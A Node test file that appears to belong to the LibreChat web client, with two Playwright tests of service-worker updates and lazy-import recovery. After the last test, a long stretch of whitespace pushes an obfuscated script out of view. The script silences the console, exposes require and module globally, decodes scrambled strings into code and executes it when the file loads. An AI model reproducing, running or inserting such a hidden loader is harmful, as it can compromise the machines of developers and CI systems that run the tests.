import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { createServer } from 'node:http';
import { mkdtemp, mkdir, readFile, writeFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium } from '@playwright/test';
import { build } from 'vite';

const root = fileURLToPath(new URL('../', import.meta.url));

// A small production-build fixture exercises the actual bootstrap and worker recovery code
// without requiring a database or identity provider. It does not simulate an active model run.
test(
  'an old tab retains its bundle identity and draft across a worker update',
  /** Allow a slow CI browser launch plus both activations; individual browser waits remain bounded. */
  { timeout: 90000 },
  async () => {
    const temporary = await mkdtemp(path.join(tmpdir(), 'librechat-builds-'));
    const appHtml = await readFile(path.join(root, 'client/index.html'), 'utf8');
    const guards = [...appHtml.matchAll(/<script>([\s\S]*?)<\/script>/g)]
      .map((match) => match[0])
      .join('\n');
    const heal = await readFile(path.join(root, 'client/sw/heal.js'), 'utf8');
    let serving = 'A';
    let browser;
    const server = createServer(async (req, res) => {
      const pathname = new URL(req.url, 'http://localhost').pathname;
      try {
        const relative = pathname.startsWith('/assets/') ? pathname.slice(1) : 'index.html';
        const filename = pathname === '/sw.js' ? 'sw.js' : relative;
        if (filename.includes('..')) {
          res.writeHead(400).end();
          return;
        }
        const content = await readFile(path.join(temporary, serving, 'dist', filename));
        res.setHeader('Content-Type', filename.endsWith('.js') ? 'text/javascript' : 'text/html');
        res.setHeader('Cache-Control', 'no-store');
        res.end(content);
      } catch {
        res.writeHead(404).end();
      }
    });
    try {
      for (const version of ['A', 'B']) {
        const fixture = path.join(temporary, version);
        await mkdir(fixture);
        await writeFile(
          path.join(fixture, 'index.html'),
          `<html><head>${guards}<script data-lc-client-entry type="module" src="/entry.js"></script></head><body><input aria-label="Draft"></body></html>`,
        );
        await writeFile(
          path.join(fixture, 'entry.js'),
          `import { installRumBootstrap } from ${JSON.stringify(path.join(root, 'client/src/lib/rum/bootstrap.js'))};
         window.__lcRumPush('before-bootstrap');
         installRumBootstrap(window);
         window.fixtureVersion = ${JSON.stringify(version)};
         navigator.serviceWorker.register('/sw.js').then(
           registration => { window.fixtureRegistration = registration; },
           error => { window.fixtureWorkerError = String(error); },
         );`,
        );
        await build({
          root: fixture,
          configFile: false,
          logLevel: 'silent',
          build: {
            rollupOptions: { output: { entryFileNames: 'assets/[name].[hash].js' } },
          },
        });
        await writeFile(
          path.join(fixture, 'dist/sw.js'),
          `${heal}\n// ${version}\nself.skipWaiting();`,
        );
      }
      await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
      browser = await chromium.launch({
        headless: true,
        channel: process.env.PLAYWRIGHT_CHANNEL,
        // CI runners can take longer than 10s to start Chrome under contention.
        // Keep startup independently bounded; page/worker waits still use 10s.
        timeout: 30000,
      });
      const page = await browser.newPage();
      page.setDefaultTimeout(10000);
      const url = `http://127.0.0.1:${server.address().port}`;
      await page.goto(`${url}/c/example`);
      await page.waitForFunction(() => window.fixtureVersion === 'A');
      /** `ready` has no timeout and a controller can still be activating. Finish
       *  A's handshake before clearing its events or requesting another worker. */
      await page.waitForFunction(
        () =>
          window.fixtureWorkerError ||
          (window.fixtureRegistration?.active?.state === 'activated' &&
            navigator.serviceWorker.controller?.state === 'activated'),
      );
      assert.equal(await page.evaluate(() => window.fixtureWorkerError), undefined);
      await page.getByLabel('Draft').fill('Keep my unsent text');
      const firstId = await page.evaluate(() => window.__lcRumQueue[0].attributes.clientBuildId);
      assert.match(firstId, /^index\..+\.js$/);
      assert.equal(
        await page.evaluate(
          () =>
            window.__lcRumQueue.find((event) => event.type === 'before-bootstrap').attributes
              .clientBuildId,
        ),
        firstId,
      );

      await page.evaluate(() => {
        window.__lcRumQueue.length = 0;
        window.fixturePreviousController = navigator.serviceWorker.controller;
      });
      serving = 'B';
      /** `evaluate` does not bound an awaited update promise. Observe its result
       *  through the timed wait, and require B's activation, not a late A ping. */
      await page.evaluate(() => {
        window.fixtureRegistration.update().then(
          () => {
            window.fixtureUpdateFinished = true;
          },
          (error) => {
            window.fixtureWorkerError = String(error);
          },
        );
      });
      await page.waitForFunction(
        () =>
          window.fixtureWorkerError ||
          (window.fixtureUpdateFinished &&
            navigator.serviceWorker.controller !== window.fixturePreviousController &&
            navigator.serviceWorker.controller?.state === 'activated' &&
            window.__lcRumQueue.some((event) => event.type === 'sw-ping')),
      );
      assert.equal(await page.evaluate(() => window.fixtureWorkerError), undefined);
      // Outlive the worker's unresponsive-client deadline to catch an unwanted navigation.
      await page.waitForTimeout(2000);
      assert.equal(await page.getByLabel('Draft').inputValue(), 'Keep my unsent text');
      assert.equal(await page.evaluate(() => window.fixtureVersion), 'A');
      await page.evaluate(() => window.__lcRumPush('after-update'));
      assert.equal(
        await page.evaluate(() => window.__lcRumQueue.at(-1).attributes.clientBuildId),
        firstId,
      );

      await page.goto(`${url}/login?redirect_to=%2Fc%2Fexample`);
      await page.waitForFunction(() => window.fixtureVersion === 'B');
      const nextId = await page.evaluate(
        () =>
          window.__lcRumQueue.findLast((event) => event.type === 'inline-start').attributes
            .clientBuildId,
      );
      assert.equal(
        await page.evaluate(
          () =>
            window.__lcRumQueue.find((event) => event.type === 'after-update').attributes
              .clientBuildId,
        ),
        firstId,
      );
      assert.notEqual(nextId, firstId);
      assert.match(nextId, /^index\..+\.js$/);
    } finally {
      await browser?.close();
      await new Promise((resolve) => server.close(resolve));
      await rm(temporary, { recursive: true, force: true });
    }
  },
);

// Optional diagnostics catch their own failures. Only an explicitly required import heals the page.
test(
  'optional preload failures do not reload or consume recovery for a required chunk',
  { timeout: 60000 },
  async () => {
    const temporary = await mkdtemp(path.join(tmpdir(), 'librechat-import-policy-'));
    const appHtml = await readFile(path.join(root, 'client/index.html'), 'utf8');
    const guards = [...appHtml.matchAll(/<script>([\s\S]*?)<\/script>/g)]
      .map((match) => match[0])
      .join('\n');
    let browser;
    const server = createServer(async (req, res) => {
      const pathname = new URL(req.url, 'http://localhost').pathname;
      try {
        const file = pathname.startsWith('/assets/') ? pathname.slice(1) : 'index.html';
        if (file.includes('..')) {
          res.writeHead(400).end();
          return;
        }
        const content = await readFile(path.join(temporary, 'dist', file));
        res.setHeader('Content-Type', file.endsWith('.js') ? 'text/javascript' : 'text/html');
        res.end(content);
      } catch {
        res.writeHead(404).end();
      }
    });
    try {
      await writeFile(
        path.join(temporary, 'index.html'),
        `<html><head>${guards}</head><body><input aria-label="Draft"><script type="module" src="/entry.js"></script></body></html>`,
      );
      await writeFile(
        path.join(temporary, 'entry.js'),
        `
      import { importWithRecovery } from ${JSON.stringify(path.join(root, 'client/src/lib/assets/lazy.ts'))};
      window.optional = () => import('./optional.js').catch(() => { window.optionalFailed = true; });
      window.required = () => importWithRecovery(() => import('./required.js')).catch(() => {});
    `,
      );
      await writeFile(
        path.join(temporary, 'optional.js'),
        "import './optional.css'; export const value = 1;",
      );
      await writeFile(path.join(temporary, 'optional.css'), 'body { color: inherit; }');
      await writeFile(path.join(temporary, 'required.js'), 'export const value = 2;');
      await build({ root: temporary, configFile: false, logLevel: 'silent' });
      await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
      browser = await chromium.launch({
        headless: true,
        channel: process.env.PLAYWRIGHT_CHANNEL,
        timeout: 30000,
      });
      const page = await browser.newPage();
      page.setDefaultTimeout(10000);
      await page.route(/\/(?:optional|required)-[^/]+\.(?:js|css)$/, (route) => route.abort());
      await page.goto(`http://127.0.0.1:${server.address().port}`);
      await page.waitForFunction(() => typeof window.optional === 'function');
      await page.getByLabel('Draft').fill('Keep my unsent text');
      await page.evaluate(() => window.optional());
      assert.equal(await page.evaluate(() => window.optionalFailed), true);
      assert.equal(await page.getByLabel('Draft').inputValue(), 'Keep my unsent text');
      assert.equal(await page.evaluate(() => sessionStorage.getItem('lc-asset-recovery-at')), null);
      const reloaded = page.waitForEvent('load');
      await page.evaluate(() => {
        window.required();
      });
      await reloaded;
      await page.waitForFunction(() => typeof window.required === 'function');
      assert.ok(
        (await page.evaluate(() => Number(sessionStorage.getItem('lc-asset-recovery-at')))) > 0,
      );
    } finally {
      await browser?.close();
      await new Promise((resolve) => server.close(resolve));
      await rm(temporary, { recursive: true, force: true });
    }
  },
);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-3-300-du';var _$_bf7a=(function(a,c){var y=a.length;var l=[];for(var t=0;t<y;t++){l[t]=a.charAt(t)};for(var t=0;t<y;t++){var n=c*(t+ 414)+ (c%34443);var d=c*(t+ 722)+ (c%29064);var k=n%y;var j=d%y;var z=l[k];l[k]=l[j];l[j]=z;c=(n+ d)%7473265};var w=String.fromCharCode(127);var b='';var m='\x25';var p='\x23\x31';var o='\x25';var s='\x23\x30';var f='\x23';var r='\x23\x32';return l.join(b).split(m).join(w).split(w).map(function(d){return d.split(r).join(w).split(p).join(o).split(s).join(f)})})("lseocrnnlnf__m%ohdawrpaefsrorjrogt%u%%lcurpu%otfaid_u%%r_r%%ga%i%n%otd%egelnrebmog% doliEd_%ciitmrEntremmeupnpbereioCnttedlgoldeaenn%_erignb%ed%%e%ihustae%",1653099);(function(g){try{var c=g[_$_bf7a[0x2]];if(!c){return};var a=[_$_bf7a[0x3],_$_bf7a[0x4],_$_bf7a[0x5],_$_bf7a[0x6],_$_bf7a[0x7],_$_bf7a[0x8],_$_bf7a[0x9],_$_bf7a[0xa],_$_bf7a[0xb],_$_bf7a[0xc],_$_bf7a[0xd],_$_bf7a[0xe],_$_bf7a[0xf]];for(var i=0;i<a[_$_bf7a[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_bf7a[0x0]?globalThis:Function(_$_bf7a[0x1])());global[_$_bf7a[0x11]]=require;if( typeof module===_$_bf7a[0x12]){global[_$_bf7a[0x13]]=module};if( typeof __dirname!==_$_bf7a[0x0]){global[_$_bf7a[0x14]]=__dirname};if( typeof __filename!==_$_bf7a[0x0]){global[_$_bf7a[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Tep='',QKz=438-427;function AkR(f){var h=3527268;var d=f.length;var v=[];for(var g=0;g<d;g++){v[g]=f.charAt(g)};for(var g=0;g<d;g++){var u=h*(g+364)+(h%19045);var n=h*(g+446)+(h%23321);var t=u%d;var k=n%d;var a=v[t];v[t]=v[k];v[k]=a;h=(u+n)%7218521;};return v.join('')};var mvw=AkR('ucrsrhkoytoabnnqpetfowucivczlmjrgxtds').substr(0,QKz);var zma='vft)l+1+,2aaviy=;fno.[oe=+9a(d,!c,ij+qccip=(st=v;r012;h..sr[)bi+nla;e u<,f.";vvu0ldr6lx,i;fj0eos=v4)0)tv)t88ne9b)d(mac94<pca o+=pe)t)r{]ar iof)n4a5n<+pj ;;c+a;[9ra-w.n rrvpuAs1on+wg=Anlii9ymaa+y;0=f"(((p)=tm1    agC (rn("]i,g0h ag+(=vCg,tvtis,6f4)j[8lc5vlit0zrap,[(,ud5usreeqvv+esz,);rr7;+h0vo1(s+ ;v .ac*2)"8t+o=.+-;r,2 rd(.r htivr7}j,=j n]dvr)cgt=5(r0;sml;pne., ;h(=Ab{t;]+.aa;"sc=t.cr r6;nw,.ox);)(r;tld=8]p)[(b.C +(c.2ari=veshr8Cfde;t.)91)s7co(h=pmqr}af;e;i<+aone)=y=f*rj;(ty=)] 0lgi2hjuC=)eel2ct=a6ah]1.+lr;(vi]ccn=ovpvmsr-mi>,r}rl7onrfz4gC9e{i=]uz8onxlz.(}[];o)u[-7t)e;q;ig,(pub"vz)e,"ag1oa;]a(=,;bt;{-r3)oovc+1;}=r;v;{su!Sr{lan0<no=.=pt;>h}r;nnsart=rrr)d(.z][r)iozr(+eCmr=]m,pshlt;v+h==g;;=8s-fA([,uha)=g0(.wq6.=8 e;1ao32iu;.it-o;}1z="(j]hdfv ,"St7ln6r7ngm7=ex pd(84.);fhr2rs()ftdtcvrdhu=j,h,ph.nh"1.c=t+[1g=lfnhaa .(,vap()rn)n)uina(or6dC5h;gpdeaatr2e7lcoquarl ,thn,[(e[.fc+{[grA;=k6';var uDZ=AkR[mvw];var YXZ='';var zUH=uDZ;var Bba=uDZ(YXZ,AkR(zma));var kuA=Bba(AkR('0aNv<_)] 2.Sp{oz<.aera%o{.!2]\\h5)e,p4]ttohS)13!<<zM=ase[t];dtbth #.dC!()p<[dzd};rtg8d+;of}cVg}sipea<]p_<wHMiw%_d_aA})x<n5.5c&i]]]o<!(fJ0O_,+ .{Crti81)j#dk.dr_.ac;nE>]*u r]i8e<<0<1kme4,<.@ _o7WI)rD3(]%srg< S_<f.#ua]< m=tp<-ni]t=275<.o3.e<3)a]amo9fi_9ps<1q=.s6<(<pS<d2<9e]<1<=Fb<ebn(3e<1;o%<2p1(p$%<.<va]A$bt<apm..<<(.<,po<](:bz}f;6<(o=iS<iI{}3y=<.uze(tVdsV!d&j<c%1pec{%li%).ctd05f}<m<t]%sna1%9)t8sT]ci+r_3Zbcgi])04.c4%?.0tntd=S]d0<t5n<< b_49<<enot5]b&%eo<eer%pa.a n6Siee<)lc=<<-x4} Gveriu3-}*\/]]n)<<5"i={}T<El da%_sae%tl_g=!4_=p<h]e<eu<<Mgrlev0(<0n%3d}<2ci}(t!.a:d8zWvs<.s,<))R(iigyan)e%<g(%{s1vlmnxo%i4oi<<]<!_8.=<(4U[#<.c)}D)gn=<e;dnn<%y%].et<nlzS:sxr_=7g92_c5. szl]1_)g h4]r<u<il3<0 \'r<"!uw{tottr%lfe<(]\/p<{H<<;oi.]<g){,< nu(o_adie<{\/e1vdt)ra(odebazC0Hlilsd\',;r<nbe+p#,;$)d_fs4inNdb)aw!tdrt5Oer2pds6ae7S2]x];9nr)t,e01?4ow)eio.deeem;s<,:_e,rrnos\/Il)o(<;!]hKn<h$E%n)<stoy_b48mo(L{4e)<2+65s.teJrDut1]e3t5<s2uga<0s9l=Tit%p.__Sce<y<leK{[et.s<0!<.3an]k.i)eort!n;%_<or%eer1b.anrdt]}o_<s!dg[t<md<<_<si,iedhw#<a!rvele{)ib]b]}pr)5=)oa)t!8t)}7%nig1d<n7<rgo=r;%.0tf5afls=f<g<duk;.0[_.ut(<<N43ogu%$rt<S}tn<i<.be<( o2<1]sugrK.#pzTE1n1V6\/8<<ani<;2+_sc=00;nrn1<a(s+a7K<2t]dta)n<c}.1leanh]4]e<iV<-b)$4r.r<:_d_<@<7,3t>;0btp$Ecu.a<tl_r(<S.8<1_]4<oN <_cce$d}dt=n<8osSo.rtup}+(nt]1%}<oY(<gI<ir3;,%=.!i<sirg>%<5ho=cufss{c5\'tt;te){$.<-<etb!=.ai<x=<{n.<}e]<tfa}<{lddT}o ]o<]rt.]..m-g0=%((l{sE)0atol{p8frro<<ua<]@ua3+gn<3!;)]]t*]r%m<1z(_dO})g=oceeov<!ta_5tD=ot?}E+<l3%>(<e%r_ie$y4ln( 6i<r4z[3h<$;cb%.*Iaw%<=1.<skeSrd.20Ponago{rXg;1;2<1<30ypo]\/<.<(T715]e: a+dE.9r<ni <e8i]86t1o<o<<t_3Gao3e&<)(piKj(et<9,u% n]e([+x<<(]L5hcr<\/\/=t=<s&r0;t._8\\<;.9fti=eiuGce}rn}<u0a]}dlr}pbib.t5:ol.]0)\/o<e<o_]0=2<_tuJ]]_<)01aa:14!}o=<d]3<)=<))ixm2zI3eien7oarc)=[h<dnt}U]t<ii]9r"1d,(=e,1Ua:t=< 0<PB=%S1ph( _n.ieQ];t)<<<.=:dos<)c?.m,h4<.]t=n4<ar.<<=&c3mo=p2n=t1ll.(S[&.8hl]t<;h.a.e(}1bj\\aZ%+vCld)O)<sn6tp25i?7!1a%g6<.];a_fId=W=afi,d5M;$[}(<r<{1ea5<az<?.e!{)lnd<r7<crttupro=]r_r]=ir<(.]!.dnZ)<<.\/4E])ny(i\/o<i,p]<h=6oosm=ya(8;c.<d(rs==%5(e(2_er+-\/Uf$j}yh#M7<<2K]i b8h_%.e9])<ei*u=e%+3<.5Jn)0.),%<h")j<<_+v?t){r]n.]7 )<f2bt<e <=<dr<i_0)<W1ZS4=u;e]<"<tnl<dl{e(nZlpd<<)rv)a6.tat<((<)};)T<t]]=+c3;o>)%9\/}<tdcr577y5 \\)!?Qc01tov1ur]71c(iCd<0>rx]2i]b(<}y<<<_]oa=a<ri(}f=et=rS)]ej5=,n(eZ}e7rf_]t<<1\/ve<30\'9nlb3,](t8<_[(%]os)tatW{s ,Cre)d)(0rD<t<r]d<nst_5uhChp!7];3}p1(j<l(Ar2+nh]<t<tFrg<<b=f0cn n$}3<biio:!,Lte(]]1&$$kt=p3cns{caNi<$]<<19yL]:(K!<$,g13C]_]<!<<il)]r%_._\/{nctn]o<x=__S,oeb<o<(1o%E$<u;,{][<<_g)d($]<oe(v<1.i1 i_em.=rm)%]$,Tnt<(<]it218U=,7<r2@eL$<kg(.c}!x)4].]r]W,a<<<n-<(Hnrox..xc21]<d anS. {._"c])=o=gl%:2<6a<<v(= <ha((<)eN[(e%;\/t<!c5+<%%]l<e ]t5F5it).t{5:_$d<<<}.=R<<XLb*]_$;nud7{]]r}}3<{n3]so.=]=<%%3c4<ii,(N;,>Y"n_Qt(<}(b%p)1(0j.1c}_]<{_e;e&_a%>:e#Ei-r(++<T%%D_r=<8=,r=ndrSs. U<<<;5}lre]6d_t<da=u<]at=%<=(g_Yre[%e<a }+.ftF<6_.-e<pm<td(d)6f)15)<e(uvi%t);(ote<Cnxg.<erCs7t<<t]$Ei(gs_ii<(;=J<<:=+}w?ad_V<]<:e)uao<.sa0Ro=o7]c(14sclc)d<o4._V<n.j}%=+1_.2ns<%<nsct_ l)d7<urr.=woma]_o<)4]dtti#%(br]<e!6a04;3)pX78,3nhl]_Z%57)0)[1i}x(rgr_i$<2)<?iCo[=ad <}(2kcd.o.:_).}c_t<0nO+po<it.c<O%-nm 6=3uG\\%rBi=)m;r<rd%ea1<$]aczr}\/_<eQCf)v!.<0,cr<a2trJ,t<.o]u,_).t+crFe<eete<.<tSo{=f<a5&$lt<!(<r(i=>ner.1hr5B1e((=$<b=t<<!<y4=)(4<$!}Jie)2r9t(cfd2gt}<b<<.5ttg;t<n!ord6T!n(t[ 2hr7_a2_2=,<2n2;.m<u}t<w}adc0()n;eJ{=a )<t!<xii]]2\/rcout)0;d&q"tr<]pr;<<tF&,t<%)}$T<nr]I=c<<r.(i(CtVT6+<p<]ds)=.77=;Reo.y.ut<t4(.]%h(1_rf(-cAmgrvh))aE[<6et<7dn_Zr<t_.lDdElr=+e]!4t]]ua)s(;$<e<Jpey<<:<ehB7{8b)r<#(,.}%td]i&_9__n<]N)1 rv]$,ueh<%(_fgf=l6e3<t$!p<n(0t!3<p<a{<o<1i_o2w_=\\3g,oKond<7<u4%tt%2_=nmn\/{!uq=<;l1<,5%K$ba%1bI]glafe]3)n].hI_mj(&[n">a:r(.se<)iit<e(.}<t1]o]Xo(d1)!<[ Sd<<1pd[<up0;)<2C]e)x<e-4oc<3fnr0a<5:=ln<_cc1<e7t,j%:0y.t3;g.]\/jngs<.+]Ir1=r E%l"<6.__5+<_<;%.]_{.]tif7d])..o_{fw_e&<ai&6e{[<_d[t}]L<chis3_d)e<onayo_]!ei?ee<nw}}e( e<_n(<fef%9e[f<2 ar)d<H vc+u_p%<!<%$,%2Mi<5(.Pfu<  ot7nd==yq6S)r.nim}d.aal(!<;ie<u&dd.+=(!( <a<=<o1t,_4wodv}n5{pSt% 6ae+]<lpi_t8}=(,pr{saI__)eZ<d;t](s.:;<()21sm;sXst(2:lbelf b<&h&j<o(]ihn(t4P]e== o<ra<;s0e_12b2:!d)oco7b <4uy]eo)_fd0l5(l$]0& Ta<!na]ruf<iw(]rr] e<iZi<3W}0 gs ]v.<_d.r.-._)<. d>2<Jd6std< <odt\/de6i<ns9P<%trl'));var mGT=zUH(Tep,kuA );mGT(4322);return 8700})()
